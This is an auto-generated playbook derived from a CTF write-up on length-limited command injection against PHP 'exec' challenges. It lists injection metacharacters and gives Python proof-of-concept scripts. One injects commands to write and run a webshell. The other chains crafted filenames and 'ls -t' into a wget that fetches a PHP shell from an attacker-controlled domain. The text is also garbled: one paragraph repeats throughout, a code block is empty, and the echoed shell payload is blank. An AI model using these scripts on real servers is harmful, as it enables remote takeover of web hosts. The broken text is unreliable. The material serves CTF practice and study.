# exec

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-1C6BD6084C6F61D0`
> Repository: imagemlt/CTF_web_dockers
> Original path: exec/README.md
> Source: https://github.com/imagemlt/CTF_web_dockers/blob/55cf0bbd3e5f101993f851f333251fcaff5e3bfd/exec/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** CTF Web Dockers
**Difficulty:** 

## Description

1. 最短的shell是 <?$_GET[c] ; 一共十四个字符 所以,直接写shell,长度肯定是不够的 所以思路是先写命令到一个文件中,然后用 sh filename 执行脚本,获取shell 2. 第二种获得shell的方法 前提是你需要有一个比较短的域名,然后在服务器的根目录下写一个302跳转

## Concept

1. 最短的shell是 <?$_GET[c] ; 一共十四个字符 所以,直接写shell,长度肯定是不够的 所以思路是先写命令到一个文件中,然后用 sh filename 执行脚本,获取shell 2. 第二种获得shell的方法 前提是你需要有一个比较短的域名,然后在服务器的根目录下写一个302跳转

## Objective

Reproduce the documented solution for exec and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 任意命令writeup
- [exec2](./exec2.php) 当可输入的字符不够长时,这里包含分割符一共可输入13个字符
- [exec2](./exec2.php) 当可输入的字符不够长时,这里包含分割符一共可输入13个字符 (command 2)
- [exec2](./exec2.php) 当可输入的字符不够长时,这里包含分割符一共可输入13个字符 (command 3)

## Tools

wget, python

## Phases

### analysis: 任意命令writeup

linux 上任意命令执行,一般会用到下面几个字符

```bash
`   |   ||   &   &&   .   ;   -   <>   $    %0a
```

### analysis: [exec2](./exec2.php) 当可输入的字符不够长时,这里包含分割符一共可输入13个字符

1. 最短的shell是 <?$_GET[c] ; 一共十四个字符 所以,直接写shell,长度肯定是不够的 所以思路是先写命令到一个文件中,然后用 sh filename 执行脚本,获取shell 2. 第二种获得shell的方法 前提是你需要有一个比较短的域名,然后在服务器的根目录下写一个302跳转

```python
#!/usr/bin/python 
#conding: -*-utf-8-*-   

# exp.py    

import requests as req 

url = "http://localhost/ctf/exec2.php"
for i in "echo '' > shell.php ":
    data = {"ip":"0.0.0.0;echo -n \\"+i+">>1"}
    res = req.post(url,data=data)
    # print data['ip']
    # print res.text 
print "[*] bash shell upload successful!"

data={"ip":"0.0.0.0;bash 1"}
res=req.post(url,data=data)

shell="http://127.0.0.1/ctf/shell.php"

res=req.get(shell)
if  res.status_code == 200:
    print "[*] get shell successful"
```

### analysis: [exec2](./exec2.php) 当可输入的字符不够长时,这里包含分割符一共可输入13个字符 (command 2)

1. 最短的shell是 <?$_GET[c] ; 一共十四个字符 所以,直接写shell,长度肯定是不够的 所以思路是先写命令到一个文件中,然后用 sh filename 执行脚本,获取shell 2. 第二种获得shell的方法 前提是你需要有一个比较短的域名,然后在服务器的根目录下写一个302跳转

```php
// index.php
```

### analysis: [exec2](./exec2.php) 当可输入的字符不够长时,这里包含分割符一共可输入13个字符 (command 3)

1. 最短的shell是 <?$_GET[c] ; 一共十四个字符 所以,直接写shell,长度肯定是不够的 所以思路是先写命令到一个文件中,然后用 sh filename 执行脚本,获取shell 2. 第二种获得shell的方法 前提是你需要有一个比较短的域名,然后在服务器的根目录下写一个302跳转

```bash
#1.sh
echo '' > shell.php
```

### analysis: [exec3](./exec3.php)

这是7个字符get shell的题目,writeup在这里 下面只写一个python的poc吧

```python
#!/usr/bin/python
#-*- coding: utf-8 -*- 
import requests 
def GetShell():
    url = "http://{target_ip}/shell.php?1="
    fileNames = ["1.php","-O\ \\","cn\ \\","\ a.\\","wget\\"] 
    # linux创建中间有空格的文件名，需要转义，所以有请求"cn\ \\"
    # 可以修改hosts文件，让a.cn指向一个自己的服务器。
    # 在a.cn 的根目录下创建index.html ，内容是一个php shell 
    for fileName in fileNames:
        createFileUrl = url+">"+fileName
        print createFileUrl 
        requests.get(createFileUrl)
    getShUrl = url + "ls -t>1"
    print getShUrl
    requests.get(getShUrl)
    getShellUrl = url + "sh 1"
    print getShellUrl
    requests.get(getShellUrl)
    shellUrl = "http://{target_ip}/1.php"
    response = requests.get(shellUrl)
    if response.status_code == 200:
        print "[*] Get shell !"
    else :
        print "[*] fail!"
if __name__ == "__main__":
    GetShell()
```

## Source

- Repository: `imagemlt/CTF_web_dockers`
- Path: `exec/README.md`
- Commit: `55cf0bbd3e5f101993f851f333251fcaff5e3bfd`
- URL: https://github.com/imagemlt/CTF_web_dockers/blob/55cf0bbd3e5f101993f851f333251fcaff5e3bfd/exec/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
